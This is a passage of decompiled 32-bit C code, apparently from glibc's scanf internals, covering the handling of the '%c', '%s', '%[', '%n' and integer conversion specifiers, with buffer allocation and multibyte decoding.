                if (local_1f4 == (int *)0x0) goto switchD_080d5718_caseD_26;
                *(undefined4 *)((int)ppuVar27 + -4) = 400;
                *(undefined4 *)((int)ppuVar27 + -8) = 0x80d5a43;
                local_150 = (undefined4 *)malloc(*(size_t *)((int)ppuVar27 + -4));
                *local_1f4 = (int)local_150;
                local_1f0 = 100;
                uVar31 = local_234;
              }
              if (local_150 == (undefined4 *)0x0) goto switchD_080d5718_caseD_26;
            }
            local_234 = uVar31;
            if (local_14c == 0xffffffff) goto LAB_080d53d7;
            pbVar26 = (byte *)param_1->_IO_read_ptr;
            if (pbVar26 < param_1->_IO_read_end) {
              local_14c = (uint)*pbVar26;
              param_1->_IO_read_ptr = (char *)(pbVar26 + 1);
            }
            else {
              *(_IO_FILE **)((int)ppuVar27 + -4) = param_1;
              *(undefined4 *)((int)ppuVar27 + -8) = 0x80dab70;
              local_14c = __uflow(*(_IO_FILE **)((int)ppuVar27 + -4));
            }
            if (local_14c == 0xffffffff) goto LAB_080d53e8;
            local_16c = local_16c + 1;
            local_2c = 0;
            local_28 = 0;
            if ((*(byte *)(local_214[0xd] + 1 + local_14c * 2) & 0x20) == 0) {
              uVar25 = local_218 >> 8;
              while( true ) {
                local_4c[0] = (byte)local_14c;
                if (local_134[1] == 0) {
                  while( true ) {
                    *(undefined4 **)((int)ppuVar27 + -4) = &local_2c;
                    *(undefined4 *)((int)ppuVar27 + -8) = 1;
                    *(undefined1 **)((int)ppuVar27 + -0xc) = local_4c;
                    *(undefined4 **)((int)ppuVar27 + -0x10) = local_150;
                    *(undefined4 *)((int)ppuVar27 + -0x14) = 0x80da6a9;
                    sVar4 = mbrtowc(*(wchar_t **)((int)ppuVar27 + -0x10),
                                    *(char **)((int)ppuVar27 + -0xc),*(size_t *)((int)ppuVar27 + -8)
                                    ,*(mbstate_t **)((int)ppuVar27 + -4));
                    if (sVar4 != 0xfffffffe) break;
                    if (local_14c == 0xffffffff) goto LAB_080d6cb6;
                    pbVar26 = (byte *)param_1->_IO_read_ptr;
                    if (pbVar26 < param_1->_IO_read_end) {
                      local_14c = (uint)*pbVar26;
                      param_1->_IO_read_ptr = (char *)(pbVar26 + 1);
                    }
                    else {
                      *(_IO_FILE **)((int)ppuVar27 + -4) = param_1;
                      *(undefined4 *)((int)ppuVar27 + -8) = 0x80da732;
                      local_14c = __uflow(*(_IO_FILE **)((int)ppuVar27 + -4));
                    }
                    if (local_14c == 0xffffffff) goto LAB_080d6cb6;
                    local_16c = local_16c + 1;
                    local_4c[0] = (byte)local_14c;
                  }
                }
                else {
                  *(undefined4 **)((int)ppuVar27 + -4) = &local_2c;
                  *(undefined4 *)((int)ppuVar27 + -8) = 1;
                  *(undefined1 **)((int)ppuVar27 + -0xc) = local_4c;
                  *(undefined4 *)((int)ppuVar27 + -0x10) = 0;
                  *(undefined4 *)((int)ppuVar27 + -0x14) = 0x80d5b02;
                  sVar4 = mbrtowc(*(wchar_t **)((int)ppuVar27 + -0x10),
                                  *(char **)((int)ppuVar27 + -0xc),*(size_t *)((int)ppuVar27 + -8),
                                  *(mbstate_t **)((int)ppuVar27 + -4));
                  while (sVar4 == 0xfffffffe) {
                    if (local_14c == 0xffffffff) goto LAB_080d6cb6;
                    pbVar26 = (byte *)param_1->_IO_read_ptr;
                    if (pbVar26 < param_1->_IO_read_end) {
                      local_14c = (uint)*pbVar26;
                      param_1->_IO_read_ptr = (char *)(pbVar26 + 1);
                    }
                    else {
                      *(_IO_FILE **)((int)ppuVar27 + -4) = param_1;
                      *(undefined4 *)((int)ppuVar27 + -8) = 0x80da868;
                      local_14c = __uflow(*(_IO_FILE **)((int)ppuVar27 + -4));
                    }
                    if (local_14c == 0xffffffff) goto LAB_080d6cb6;
                    local_16c = local_16c + 1;
                    local_4c[0] = (byte)local_14c;
                    *(undefined4 **)((int)ppuVar27 + -4) = &local_2c;
                    *(undefined4 *)((int)ppuVar27 + -8) = 1;
                    *(undefined1 **)((int)ppuVar27 + -0xc) = local_4c;
                    *(undefined4 *)((int)ppuVar27 + -0x10) = 0;
                    *(undefined4 *)((int)ppuVar27 + -0x14) = 0x80d5b62;
                    sVar4 = mbrtowc(*(wchar_t **)((int)ppuVar27 + -0x10),
                                    *(char **)((int)ppuVar27 + -0xc),*(size_t *)((int)ppuVar27 + -8)
                                    ,*(mbstate_t **)((int)ppuVar27 + -4));
                  }
                }
                if (sVar4 != 1) goto LAB_080d6cb6;
                local_150 = local_150 + 1;
                uVar31 = local_234;
                if ((local_134[1] == 0) && ((uVar25 & 1) != 0)) {
                  iVar20 = *local_1f4;
                  iVar9 = local_1f0 * 4;
                  if (local_150 == (undefined4 *)(iVar20 + iVar9)) {
                    *(uint *)((int)ppuVar27 + -4) = local_1f0 << 3;
                    *(int *)((int)ppuVar27 + -8) = iVar20;
                    *(undefined4 *)((int)ppuVar27 + -0xc) = 0x80da70b;
                    pvVar7 = realloc(*(void **)((int)ppuVar27 + -8),*(size_t *)((int)ppuVar27 + -4))
                    ;
                    if (pvVar7 == (void *)0x0) {
                      *(int *)((int)ppuVar27 + -4) = iVar9 + 4;
                      *(int *)((int)ppuVar27 + -8) = *local_1f4;
                      *(undefined4 *)((int)ppuVar27 + -0xc) = 0x80da74c;
                      pvVar7 = realloc(*(void **)((int)ppuVar27 + -8),
                                       *(size_t *)((int)ppuVar27 + -4));
                      if (pvVar7 == (void *)0x0) {
                        *(undefined4 *)(*local_1f4 + -4 + iVar9) = 0;
                        local_220 = local_220 + 1;
                        uVar25 = 2;
                        goto LAB_080d5401;
                      }
                      *local_1f4 = (int)pvVar7;
                      local_150 = (undefined4 *)(iVar9 + (int)pvVar7);
                      local_1f0 = local_1f0 + 1;
                      uVar31 = local_234;
                    }
                    else {
                      *local_1f4 = (int)pvVar7;
                      local_150 = (undefined4 *)(iVar9 + (int)pvVar7);
                      local_1f0 = local_1f0 << 1;
                      uVar31 = local_234;
                    }
                  }
                }
                if ((0 < (int)local_21c) && (local_21c = local_21c - 1, (int)local_21c < 1))
                goto LAB_080d5c31;
                if (local_14c == 0xffffffff) break;
                pbVar26 = (byte *)param_1->_IO_read_ptr;
                local_234 = uVar31;
                if (pbVar26 < param_1->_IO_read_end) {
                  local_14c = (uint)*pbVar26;
                  param_1->_IO_read_ptr = (char *)(pbVar26 + 1);
                }
                else {
                  *(_IO_FILE **)((int)ppuVar27 + -4) = param_1;
                  *(undefined4 *)((int)ppuVar27 + -8) = 0x80dab95;
                  local_14c = __uflow(*(_IO_FILE **)((int)ppuVar27 + -4));
                }
                if (local_14c == 0xffffffff) {
                  local_210 = *(undefined4 *)(in_GS_OFFSET + -0x18);
                  uVar31 = local_234;
                  goto LAB_080d5c31;
                }
                local_16c = local_16c + 1;
                if ((*(byte *)(local_214[0xd] + 1 + local_14c * 2) & 0x20) != 0) goto LAB_080d5c19;
              }
              *(undefined4 *)(in_GS_OFFSET + -0x18) = local_210;
            }
            else {
LAB_080d5c19:
              local_16c = local_16c - 1;
              *(uint *)((int)ppuVar27 + -4) = local_14c & 0xff;
              *(_IO_FILE **)((int)ppuVar27 + -8) = param_1;
              *(undefined4 *)((int)ppuVar27 + -0xc) = 0x80d5c2f;
              _IO_sputbackc();
              uVar31 = local_234;
            }
LAB_080d5c31:
            if (local_134[1] == 0) {
              *local_150 = 0;
              local_150 = local_150 + 1;
              if ((local_218 & 0x100) != 0) {
                iVar20 = *local_1f4;
                iVar9 = (int)local_150 - iVar20;
                if (local_1f0 != iVar9 >> 2) {
                  local_234 = uVar31;
                  *(int *)((int)ppuVar27 + -4) = iVar9;
                  *(int *)((int)ppuVar27 + -8) = iVar20;
                  *(undefined4 *)((int)ppuVar27 + -0xc) = 0x80d5c88;
                  pvVar7 = realloc(*(void **)((int)ppuVar27 + -8),*(size_t *)((int)ppuVar27 + -4));
                  uVar31 = local_234;
                  if (pvVar7 != (void *)0x0) {
                    *local_1f4 = (int)pvVar7;
                  }
                }
              }
              goto LAB_080d60a0;
            }
            goto LAB_080d5dfa;
          case 0x58:
          case 0x78:
            local_1e8 = 0;
            local_208 = (char *)0x10;
            local_204 = 0;
            break;
          case 0x5b:
            local_221 = (byte)local_218 & 1;
            if ((local_218 & 1) == 0) {
              if ((local_218 & 8) == 0) {
                if ((local_218 & 0x100) == 0) {
                  if (local_1d4 == 0) {
                    local_14 = local_14 + 1;
                    local_1f8 = (undefined1 *)*puVar12;
                  }
                  else {
                    local_1c = (undefined4 *)param_3;
                    if (local_1d4 != 1) {
                      iVar20 = 0;
                      do {
                        local_1c = local_1c + 1;
                        iVar20 = iVar20 + 1;
                      } while (iVar20 != local_1d4 - 1);
                    }
                    puVar12 = local_1c;
                    local_1c = local_1c + 1;
                    local_1f8 = (undefined1 *)*puVar12;
                  }
                }
                else {
                  if (local_1d4 == 0) {
                    local_14 = local_14 + 1;
                    local_1f4 = (int *)*puVar12;
                  }
                  else {
                    local_1c = (undefined4 *)param_3;
                    if (local_1d4 != 1) {
                      iVar20 = 0;
                      do {
                        local_1c = local_1c + 1;
                        iVar20 = iVar20 + 1;
                      } while (local_1d4 - 1 != iVar20);
                    }
                    puVar12 = local_1c;
                    local_1c = local_1c + 1;
                    local_1f4 = (int *)*puVar12;
                  }
                  if (local_1f4 == (int *)0x0) goto switchD_080d5718_caseD_26;
                  *(undefined4 *)((int)ppuVar27 + -4) = 100;
                  *(undefined4 *)((int)ppuVar27 + -8) = 0x80d7605;
                  local_1f8 = (undefined1 *)malloc(*(size_t *)((int)ppuVar27 + -4));
                  *local_1f4 = (int)local_1f8;
                  local_1f0 = 100;
                }
                if (local_1f8 == (undefined1 *)0x0) {
                  uVar25 = 2;
                  goto LAB_080d5401;
                }
              }
            }
            else if ((local_218 & 8) == 0) {
              if ((local_218 & 0x100) == 0) {
                if (local_1d4 == 0) {
                  local_14 = local_14 + 1;
                  local_150 = (undefined4 *)*puVar12;
                }
                else {
                  local_1c = (undefined4 *)param_3;
                  if (local_1d4 != 1) {
                    iVar20 = 0;
                    do {
                      local_1c = local_1c + 1;
                      iVar20 = iVar20 + 1;
                    } while (local_1d4 - 1 != iVar20);
                  }
                  puVar12 = local_1c;
                  local_1c = local_1c + 1;
                  local_150 = (undefined4 *)*puVar12;
                }
              }
              else {
                if (local_1d4 == 0) {
                  local_14 = local_14 + 1;
                  local_1f4 = (int *)*puVar12;
                }
                else {
                  local_1c = (undefined4 *)param_3;
                  if (local_1d4 != 1) {
                    iVar20 = 0;
                    do {
                      local_1c = local_1c + 1;
                      iVar20 = iVar20 + 1;
                    } while (local_1d4 - 1 != iVar20);
                  }
                  puVar12 = local_1c;
                  local_1c = local_1c + 1;
                  local_1f4 = (int *)*puVar12;
                }
                if (local_1f4 == (int *)0x0) goto switchD_080d5718_caseD_26;
                *(undefined4 *)((int)ppuVar27 + -4) = 400;
                *(undefined4 *)((int)ppuVar27 + -8) = 0x80d5d05;
                local_150 = (undefined4 *)malloc(*(size_t *)((int)ppuVar27 + -4));
                *local_1f4 = (int)local_150;
                local_1f0 = 100;
                uVar31 = local_234;
              }
              local_234 = uVar31;
              if (local_150 == (undefined4 *)0x0) goto switchD_080d5718_caseD_26;
            }
            bVar21 = *param_2;
            if (bVar21 == 0x5e) {
              param_2 = (char *)(pbVar26 + 2);
              local_209 = 1;
            }
            else {
              local_209 = 0;
            }
            if ((int)local_21c < 0) {
              local_21c = 0x7fffffff;
            }
            if (local_e8 < (char *)0x100) {
              local_114 = (char *)((uint)((int)ppuVar27 + -0x101) & 0xfffffff0);
              local_e8 = (char *)0x100;
              ppuVar27 = (undefined1 **)((int)ppuVar27 + -0x110);
            }
            local_209 = bVar21 == 0x5e;
            *(undefined4 *)((int)ppuVar27 + -4) = 0x100;
            *(undefined4 *)((int)ppuVar27 + -8) = 0;
            *(char **)((int)ppuVar27 + -0xc) = local_114;
            *(undefined4 *)((int)ppuVar27 + -0x10) = 0x80d5d6e;
            memset(*(void **)((int)ppuVar27 + -0xc),*(int *)((int)ppuVar27 + -8),
                   *(size_t *)((int)ppuVar27 + -4));
            bVar21 = *param_2;
            if ((bVar21 == 0x5d) || (pbVar26 = (byte *)param_2, bVar21 == 0x2d)) {
              local_114[bVar21] = '\x01';
              pbVar26 = (byte *)param_2 + 1;
              bVar21 = *pbVar26;
            }
LAB_080d5d83:
            do {
              param_2 = (char *)(pbVar26 + 1);
              uVar31 = local_234;
              if (bVar21 == 0) goto switchD_080d5718_caseD_26;
              if (bVar21 == 0x5d) goto LAB_080d7441;
              if (((bVar21 == 0x2d) && (bVar2 = pbVar26[1], bVar2 != 0)) && (bVar2 != 0x5d)) {
                bVar18 = pbVar26[-1];
                if (bVar2 < bVar18) goto LAB_080d5d9e;
                if (bVar18 < bVar2) {
                  do {
                    local_114[bVar18] = '\x01';
                    bVar18 = bVar18 + 1;
                  } while (bVar18 < (byte)*param_2);
                  bVar21 = *param_2;
                  pbVar26 = (byte *)param_2;
                  goto LAB_080d5d83;
                }
              }
              else {
LAB_080d5d9e:
                local_114[bVar21] = '\x01';
              }
              bVar21 = *param_2;
              pbVar26 = (byte *)param_2;
            } while( true );
          case 99:
            if ((local_218 & 1) != 0) goto switchD_080d5718_caseD_43;
            local_218 = local_218 >> 3;
            uVar25 = local_218 & 1;
            if (uVar25 == 0) {
              if (local_1d4 == 0) {
                local_14 = local_14 + 1;
                local_1f8 = (undefined1 *)*puVar12;
              }
              else {
                local_1c = (undefined4 *)param_3;
                if (local_1d4 != 1) {
                  iVar20 = 0;
                  do {
                    local_1c = local_1c + 1;
                    iVar20 = iVar20 + 1;
                  } while (iVar20 != local_1d4 - 1);
                }
                puVar12 = local_1c;
                local_1c = local_1c + 1;
                local_1f8 = (undefined1 *)*puVar12;
              }
              if (local_1f8 == (undefined1 *)0x0) goto switchD_080d5718_caseD_26;
            }
            if (local_14c == 0xffffffff) goto LAB_080d53d7;
            pbVar26 = (byte *)param_1->_IO_read_ptr;
            if (pbVar26 < param_1->_IO_read_end) {
              local_14c = (uint)*pbVar26;
              param_1->_IO_read_ptr = (char *)(pbVar26 + 1);
            }
            else {
              *(_IO_FILE **)((int)ppuVar27 + -4) = param_1;
              *(undefined4 *)((int)ppuVar27 + -8) = 0x80da60b;
              local_14c = __uflow(*(_IO_FILE **)((int)ppuVar27 + -4));
              uVar31 = local_234;
            }
            local_234 = uVar31;
            if (local_14c == 0xffffffff) goto LAB_080d53e8;
            uVar22 = local_16c + 1;
            if (local_21c == 0xffffffff) {
              iVar20 = 0;
            }
            else {
              iVar20 = local_21c - 1;
            }
            if (uVar25 != 0) {
              if (iVar20 < 1) {
                local_16c = uVar22;
              }
              else {
                uVar25 = iVar20 + uVar22;
                while( true ) {
                  pbVar26 = (byte *)param_1->_IO_read_ptr;
                  if (pbVar26 < param_1->_IO_read_end) {
                    local_14c = (uint)*pbVar26;
                    param_1->_IO_read_ptr = (char *)(pbVar26 + 1);
                  }
                  else {
                    local_234 = uVar31;
                    *(_IO_FILE **)((int)ppuVar27 + -4) = param_1;
                    *(undefined4 *)((int)ppuVar27 + -8) = 0x80d9ba4;
                    local_14c = __uflow(*(_IO_FILE **)((int)ppuVar27 + -4));
                    uVar31 = local_234;
                  }
                  if (local_14c == 0xffffffff) break;
                  uVar22 = uVar22 + 1;
                  local_16c = uVar25;
                  if (uVar25 == uVar22) goto LAB_080d5dfa;
                }
                local_210 = *(undefined4 *)(in_GS_OFFSET + -0x18);
                local_16c = uVar22;
              }
              goto LAB_080d5dfa;
            }
            *local_1f8 = (byte)local_14c;
            puVar6 = local_1f8 + 1;
            if (iVar20 < 1) {
              local_16c = uVar22;
              local_1f8 = puVar6;
            }
            else {
              local_248 = puVar6 + iVar20;
              while( true ) {
                pbVar26 = (byte *)param_1->_IO_read_ptr;
                if (pbVar26 < param_1->_IO_read_end) {
                  local_14c = (uint)*pbVar26;
                  param_1->_IO_read_ptr = (char *)(pbVar26 + 1);
                }
                else {
                  local_234 = uVar31;
                  *(_IO_FILE **)((int)ppuVar27 + -4) = param_1;
                  *(undefined4 *)((int)ppuVar27 + -8) = 0x80d9d98;
                  local_14c = __uflow(*(_IO_FILE **)((int)ppuVar27 + -4));
                  uVar31 = local_234;
                }
                if (local_14c == 0xffffffff) break;
                uVar22 = uVar22 + 1;
                *puVar6 = (byte)local_14c;
                puVar6 = puVar6 + 1;
                local_1f8 = local_248;
                if (local_248 == puVar6) {
                  local_16c = uVar22;
                  goto LAB_080d60a0;
                }
              }
              local_210 = *(undefined4 *)(in_GS_OFFSET + -0x18);
              local_16c = uVar22;
              local_1f8 = puVar6;
            }
            goto LAB_080d60a0;
          case 100:
            local_1e8 = 0;
            local_208 = (char *)0xa;
            local_204 = 1;
            break;
          case 0x69:
            local_1e8 = 0;
            local_208 = (char *)0x0;
            local_204 = 1;
            break;
          case 0x6e:
            if ((local_218 & 8) != 0) goto LAB_080d5dfa;
            if ((local_218 & 2) == 0) {
              if ((local_218 & 4) == 0) {
                if ((local_218 & 0x200) != 0) {
                  if (local_1d4 == 0) {
                    local_14 = local_14 + 1;
                    puVar6 = (undefined1 *)*puVar12;
                  }
                  else {
                    local_1c = (undefined4 *)param_3;
                    if (local_1d4 != 1) {
                      iVar20 = 0;
                      do {
                        local_1c = local_1c + 1;
                        iVar20 = iVar20 + 1;
                      } while (iVar20 != local_1d4 - 1);
                    }
                    puVar12 = local_1c;
                    local_1c = local_1c + 1;
                    puVar6 = (undefined1 *)*puVar12;
                  }
                  *puVar6 = (undefined1)local_16c;
                  goto LAB_080d5dfa;
                }
                if (local_1d4 == 0) {
                  local_14 = local_14 + 1;
                  puVar15 = (uint *)*puVar12;
                }
                else {
                  local_1c = (undefined4 *)param_3;
                  if (local_1d4 != 1) {
                    iVar20 = 0;
                    do {
                      local_1c = local_1c + 1;
                      iVar20 = iVar20 + 1;
                    } while (iVar20 != local_1d4 - 1);
                  }
                  puVar12 = local_1c;
                  local_1c = local_1c + 1;
                  puVar15 = (uint *)*puVar12;
                }
                *puVar15 = local_16c;
                local_1ec = 0;
              }
              else {
                if (local_1d4 == 0) {
                  local_14 = local_14 + 1;
                  puVar10 = (undefined2 *)*puVar12;
                }
                else {
                  local_1c = (undefined4 *)param_3;
                  if (local_1d4 != 1) {
                    iVar20 = 0;
                    do {
                      local_1c = local_1c + 1;
                      iVar20 = iVar20 + 1;
                    } while (iVar20 != local_1d4 - 1);
                  }
                  puVar12 = local_1c;
                  local_1c = local_1c + 1;
                  puVar10 = (undefined2 *)*puVar12;
                }
                *puVar10 = (short)local_16c;
                local_1ec = 0;
              }
            }
            else {
              if (local_1d4 == 0) {
                local_14 = local_14 + 1;
                puVar15 = (uint *)*puVar12;
              }
              else {
                local_1c = (undefined4 *)param_3;
                if (local_1d4 != 1) {
                  iVar20 = 0;
                  do {
                    local_1c = local_1c + 1;
                    iVar20 = iVar20 + 1;
                  } while (iVar20 != local_1d4 - 1);
                }
                puVar12 = local_1c;
                local_1c = local_1c + 1;
                puVar15 = (uint *)*puVar12;
              }
              *puVar15 = local_16c;
              puVar15[1] = 0;
              local_1ec = 0;
            }
            goto LAB_080d521b;
          case 0x6f:
            local_1e8 = 0;
            local_208 = (char *)0x8;
            local_204 = 0;
            break;
          case 0x70:
            local_218 = local_218 & 0xfffffff9;
            local_1e8 = 1;
            local_208 = (char *)0x10;
            local_204 = 0;
            break;
          case 0x73:
            if ((local_218 & 1) != 0) goto switchD_080d5718_caseD_53;
            local_134[2] = local_218 >> 3 & 1;
            if (local_134[2] == 0) {
              if ((local_218 & 0x100) == 0) {
                if (local_1d4 == 0) {
                  local_14 = local_14 + 1;
                  local_1f8 = (undefined1 *)*puVar12;
                }
                else {
                  local_1c = (undefined4 *)param_3;
                  if (local_1d4 != 1) {
                    iVar20 = 0;
                    do {
                      local_1c = local_1c + 1;
                      iVar20 = iVar20 + 1;
                    } while (iVar20 != local_1d4 - 1);
                  }
                  puVar12 = local_1c;
                  local_1c = local_1c + 1;
                  local_1f8 = (undefined1 *)*puVar12;
                }
              }
              else {
                if (local_1d4 == 0) {
                  local_14 = local_14 + 1;
                  local_1f4 = (int *)*puVar12;
                }
                else {
                  local_1c = (undefined4 *)param_3;
                  if (local_1d4 != 1) {
                    iVar20 = 0;
                    do {
                      local_1c = local_1c + 1;
                      iVar20 = iVar20 + 1;
                    } while (iVar20 != local_1d4 - 1);
                  }
                  puVar12 = local_1c;
                  local_1c = local_1c + 1;
                  local_1f4 = (int *)*puVar12;
                }
                if (local_1f4 == (int *)0x0) goto switchD_080d5718_caseD_26;
                *(undefined4 *)((int)ppuVar27 + -4) = 100;
                *(undefined4 *)((int)ppuVar27 + -8) = 0x80d63be;
                local_1f8 = (undefined1 *)malloc(*(size_t *)((int)ppuVar27 + -4));
                *local_1f4 = (int)local_1f8;
                local_1f0 = 100;
                uVar31 = local_234;
              }
              if (local_1f8 == (undefined1 *)0x0) goto switchD_080d5718_caseD_26;
            }
            local_234 = uVar31;
            if (local_14c == 0xffffffff) goto LAB_080d53d7;
            pbVar26 = (byte *)param_1->_IO_read_ptr;
            if (pbVar26 < param_1->_IO_read_end) {
              local_14c = (uint)*pbVar26;
              param_1->_IO_read_ptr = (char *)(pbVar26 + 1);
            }
            else {
              *(_IO_FILE **)((int)ppuVar27 + -4) = param_1;
              *(undefined4 *)((int)ppuVar27 + -8) = 0x80da7cc;
              local_14c = __uflow(*(_IO_FILE **)((int)ppuVar27 + -4));
            }
            if (local_14c == 0xffffffff) goto LAB_080d53e8;
            local_16c = local_16c + 1;
            if ((*(byte *)(local_214[0xd] + 1 + local_14c * 2) & 0x20) != 0) {
LAB_080d64f7:
              local_16c = local_16c - 1;
              *(uint *)((int)ppuVar27 + -4) = local_14c & 0xff;
              *(_IO_FILE **)((int)ppuVar27 + -8) = param_1;
              *(undefined4 *)((int)ppuVar27 + -0xc) = 0x80d650d;
              _IO_sputbackc();
              uVar31 = local_234;
LAB_080d650f:
              if (local_134[2] != 0) goto LAB_080d5dfa;
              *local_1f8 = 0;
              local_1f8 = local_1f8 + 1;
              if ((local_218 & 0x100) != 0) {
                iVar20 = *local_1f4;
                uVar25 = (int)local_1f8 - iVar20;
                if (local_1f0 != uVar25) {
                  local_234 = uVar31;
                  *(uint *)((int)ppuVar27 + -4) = uVar25;
                  *(int *)((int)ppuVar27 + -8) = iVar20;
                  *(undefined4 *)((int)ppuVar27 + -0xc) = 0x80d655c;
                  pvVar7 = realloc(*(void **)((int)ppuVar27 + -8),*(size_t *)((int)ppuVar27 + -4));
                  uVar31 = local_234;
                  if (pvVar7 != (void *)0x0) {
                    *local_1f4 = (int)pvVar7;
                  }
                }
              }
              goto LAB_080d60a0;
            }
            uVar25 = local_218 >> 8;
            do {
              if (local_134[2] == 0) {
                *local_1f8 = (byte)local_14c;
                local_1f8 = local_1f8 + 1;
                if (((uVar25 & 1) != 0) &&
                   (iVar20 = *local_1f4, local_1f8 == (undefined1 *)(iVar20 + local_1f0))) {
                  uVar22 = local_1f0 << 1;
                  *(uint *)((int)ppuVar27 + -4) = uVar22;
                  *(int *)((int)ppuVar27 + -8) = iVar20;
                  *(undefined4 *)((int)ppuVar27 + -0xc) = 0x80d9647;
                  pvVar7 = realloc(*(void **)((int)ppuVar27 + -8),*(size_t *)((int)ppuVar27 + -4));
                  if (pvVar7 == (void *)0x0) {
                    uVar22 = local_1f0 + 1;
                    *(uint *)((int)ppuVar27 + -4) = uVar22;
                    *(int *)((int)ppuVar27 + -8) = *local_1f4;
                    *(undefined4 *)((int)ppuVar27 + -0xc) = 0x80da451;
                    pvVar7 = realloc(*(void **)((int)ppuVar27 + -8),*(size_t *)((int)ppuVar27 + -4))
                    ;
                    if (pvVar7 == (void *)0x0) {
LAB_080d988b:
                      *(undefined1 *)(*local_1f4 + -1 + local_1f0) = 0;
                      local_220 = local_220 + 1;
                      uVar25 = 2;
                      goto LAB_080d5401;
                    }
                    *local_1f4 = (int)pvVar7;
                    local_1f8 = (undefined1 *)((int)pvVar7 + local_1f0);
                    local_1f0 = uVar22;
                  }
                  else {
                    *local_1f4 = (int)pvVar7;
                    local_1f8 = (undefined1 *)((int)pvVar7 + local_1f0);
                    local_1f0 = uVar22;
                  }
                }
              }
              uVar31 = local_234;
              if ((0 < (int)local_21c) && (local_21c = local_21c - 1, (int)local_21c < 1))
              goto LAB_080d650f;
              if (local_14c == 0xffffffff) {
                *(undefined4 *)(in_GS_OFFSET + -0x18) = local_210;
                goto LAB_080d650f;
              }
              pbVar26 = (byte *)param_1->_IO_read_ptr;
              if (pbVar26 < param_1->_IO_read_end) {
                local_14c = (uint)*pbVar26;
                param_1->_IO_read_ptr = (char *)(pbVar26 + 1);
              }
              else {
                *(_IO_FILE **)((int)ppuVar27 + -4) = param_1;
                *(undefined4 *)((int)ppuVar27 + -8) = 0x80da87a;
                local_14c = __uflow(*(_IO_FILE **)((int)ppuVar27 + -4));
              }
              if (local_14c == 0xffffffff) {
                local_210 = *(undefined4 *)(in_GS_OFFSET + -0x18);
                uVar31 = local_234;
                goto LAB_080d650f;
              }
              local_16c = local_16c + 1;
              if ((*(byte *)(local_214[0xd] + 1 + local_14c * 2) & 0x20) != 0) goto LAB_080d64f7;
            } while( true );
          case 0x75:
            local_1e8 = 0;
            local_208 = (char *)0xa;
            local_204 = 0;
          }
          if (local_14c == 0xffffffff) goto LAB_080d53d7;
          pbVar26 = (byte *)param_1->_IO_read_ptr;
          if (pbVar26 < param_1->_IO_read_end) {
            local_14c = (uint)*pbVar26;
            param_1->_IO_read_ptr = (char *)(pbVar26 + 1);
          }
          else {
            *(_IO_FILE **)((int)ppuVar27 + -4) = param_1;
            *(undefined4 *)((int)ppuVar27 + -8) = 0x80d8fd2;
            local_14c = __uflow(*(_IO_FILE **)((int)ppuVar27 + -4));
          }
          if (local_14c == 0xffffffff) goto LAB_080d53e8;
          uVar25 = local_16c + 1;
          puVar6 = (undefined1 *)ppuVar27;
          if ((local_14c == 0x2d) || (local_14c == 0x2b)) {
            if (local_e8 == (char *)0x0) {
              local_114 = (char *)((uint)((int)ppuVar27 + -0x401) & 0xfffffff0);
              local_e8 = (char *)0x100;
              puVar6 = (undefined1 *)((int)ppuVar27 + -0x410);
            }
            *local_114 = (byte)local_14c;
            if (0 < (int)local_21c) {
              local_21c = local_21c - 1;
            }
            pbVar26 = (byte *)param_1->_IO_read_ptr;
            if (pbVar26 < param_1->_IO_read_end) {
              local_14c = (uint)*pbVar26;
              param_1->_IO_read_ptr = (char *)(pbVar26 + 1);
            }
            else {
              *(_IO_FILE **)(puVar6 + -4) = param_1;
              *(undefined4 *)(puVar6 + -8) = 0x80d9dda;
              local_14c = __uflow(*(_IO_FILE **)(puVar6 + -4));
            }
            if (local_14c == 0xffffffff) {
              local_210 = *(undefined4 *)(in_GS_OFFSET + -0x18);
              local_1dc = &_nl_current_LC_NUMERIC_used;
            }
            else {
              uVar25 = local_16c + 2;
              local_1dc = &_nl_current_LC_NUMERIC_used;
            }
          }
          else {
            local_1dc = (char *)0x0;
          }
          ppuVar27 = (undefined1 **)puVar6;
          if ((local_21c != 0) && (local_14c == 0x30)) {
            if (0 < (int)local_21c) {
              local_21c = local_21c - 1;
            }
            if (local_e8 == local_1dc) {
              local_1e0 = (char *)((int)local_e8 << 1);
              if ((char *)((int)local_e8 << 1) < (char *)0x100) {
                local_1e0 = (char *)0x100;
              }
              iVar20 = -((int)local_1e0 * 4 + 0x10);
              ppuVar27 = (undefined1 **)(puVar6 + iVar20);
              local_1e4 = (char *)((uint)(puVar6 + iVar20 + 0xf) & 0xfffffff0);
              if (local_114 != (char *)0x0) {
                *(char **)(puVar6 + iVar20 + -4) = local_e8;
                *(char **)(puVar6 + iVar20 + -8) = local_114;
                *(char **)(puVar6 + iVar20 + -0xc) =
                     (char *)((uint)(puVar6 + iVar20 + 0xf) & 0xfffffff0);
                *(undefined4 *)(puVar6 + iVar20 + -0x10) = 0x80d8dd5;
                memcpy(*(void **)(puVar6 + iVar20 + -0xc),*(void **)(puVar6 + iVar20 + -8),
                       *(size_t *)(puVar6 + iVar20 + -4));
                ppuVar27 = (undefined1 **)(puVar6 + iVar20);
              }
            }
            else {
              local_1e4 = local_114;
              local_1e0 = local_e8;
            }
            local_1e4[(int)local_1dc] = '0';
            local_1dc = local_1dc + 1;
            pbVar26 = (byte *)param_1->_IO_read_ptr;
            if (pbVar26 < param_1->_IO_read_end) {
              local_14c = (uint)*pbVar26;
              param_1->_IO_read_ptr = (char *)(pbVar26 + 1);
            }
            else {
              *(_IO_FILE **)((int)ppuVar27 + -4) = param_1;
              *(undefined4 *)((int)ppuVar27 + -8) = 0x80d9c4a;
              local_14c = __uflow(*(_IO_FILE **)((int)ppuVar27 + -4));
            }
            if (local_14c == 0xffffffff) {
              local_210 = *(undefined4 *)(in_GS_OFFSET + -0x18);
              local_16c = uVar25;
            }
            else {
              local_16c = uVar25 + 1;
            }
            pcVar28 = local_208;
            if ((local_21c == 0) || (*(int *)(local_214[0xe] + (local_14c & 0xff) * 4) != 0x78)) {
              if (local_208 != (char *)0x0) goto LAB_080d5ecd;
              local_208 = (char *)0x8;
            }
            else {
              if ((local_208 == (char *)0x0) || (local_208 == (char *)0x10)) {
                if (0 < (int)local_21c) {
                  local_21c = local_21c - 1;
                }
                if (local_14c == 0xffffffff) {
                  *(undefined4 *)(in_GS_OFFSET + -0x18) = local_210;
                  local_208 = (char *)0x10;
                  uVar31 = local_234;
                }
                else {
                  pbVar26 = (byte *)param_1->_IO_read_ptr;
                  if (pbVar26 < param_1->_IO_read_end) {
                    local_14c = (uint)*pbVar26;
                    param_1->_IO_read_ptr = (char *)(pbVar26 + 1);
                  }
                  else {
                    *(_IO_FILE **)((int)ppuVar27 + -4) = param_1;
